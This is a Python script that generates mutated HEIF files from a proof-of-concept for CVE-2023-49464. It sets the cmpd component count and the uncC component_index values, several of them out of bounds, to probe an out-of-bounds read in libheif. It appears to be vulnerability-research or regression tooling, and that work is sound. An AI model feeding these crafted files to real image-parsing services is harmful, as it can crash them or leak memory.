#!/usr/bin/env python3
"""Generate libheif.cve-2023-49464 probe cases from poc3-hof.

Usage: unci_cmpdidx_build_cases.py POC3_HOF OUTDIR

The CVE is an out-of-bounds read of cmpd->get_components()[component_index]
in UncompressedImageCodec::get_luma_bits_per_pixel_from_configuration_unci:
component_index comes from the uncC box and is used to index the cmpd
component vector with no bounds check.  poc3-hof is a single uncompressed
item whose cmpd has 3 components (valid indices 0, 1, 2) and whose uncC has
3 components; the overflow trigger is the second uncC component, whose
component_index is 1024.

The generator rewrites the second uncC component_index (file offset 131,
u16) and, for the cmpd-count cases, the cmpd component_count (file offset
96, u32) and the other uncC indices, so the invariant
component_index < cmpd.get_components().size() is probed at and around the
boundary and against two cmpd sizes.  A MANIFEST file records each case and
its fields.  The generated HEIF files are not kept under version control;
this generator and the per-case logs are.
"""
import struct
import sys
from pathlib import Path

CMPD_COUNT_OFF = 96        # u32 component_count inside the cmpd box body
UNCC_IDX_OFF = [126, 131, 136]   # u16 component_index of uncC components 0,1,2

# name -> (cmpd_count, [uncC index0, index1, index2])
CASES = {
    # cmpd count 3 (valid indices 0,1,2): vary the second uncC index
    "idx_in0":      (3, [0, 0, 2]),
    "idx_in1":      (3, [0, 1, 2]),
    "idx_in2":      (3, [0, 2, 2]),
    "idx_eq3":      (3, [0, 3, 2]),
    "idx_oob4":     (3, [0, 4, 2]),
    "idx_oob8":     (3, [0, 8, 2]),
    "idx_oob64":    (3, [0, 64, 2]),
    "idx_oob1024":  (3, [0, 1024, 2]),
    "idx_oob32768": (3, [0, 32768, 2]),
    "idx_oob65535": (3, [0, 65535, 2]),
    # cmpd count 1 (valid index 0 only): the boundary moves to 1
    "cmpd1_allin":  (1, [0, 0, 0]),
    "cmpd1_idx1":   (1, [0, 1, 0]),
    # cmpd count 2 (valid indices 0,1): the boundary moves to 2
    "cmpd2_allin":  (2, [0, 1, 0]),
    "cmpd2_idx2":   (2, [0, 2, 0]),
}


def main():
    src = Path(sys.argv[1]).read_bytes()
    outdir = Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    manifest = []
    for name, (cmpd_count, idxs) in CASES.items():
        b = bytearray(src)
        b[CMPD_COUNT_OFF:CMPD_COUNT_OFF + 4] = struct.pack(">I", cmpd_count)
        for off, idx in zip(UNCC_IDX_OFF, idxs):
            b[off:off + 2] = struct.pack(">H", idx)
        (outdir / f"{name}.heif").write_bytes(b)
        needed = cmpd_count
        max_idx = max(idxs)
        oob = max_idx >= needed
        manifest.append(f"{name}\tcmpd_count={cmpd_count}\tuncC_indices={idxs}\toob={oob}")
    (outdir / "MANIFEST").write_text("\n".join(manifest) + "\n")
    print(f"wrote {len(CASES)} cases to {outdir}")
    print("\n".join(manifest))


if __name__ == "__main__":
    main()
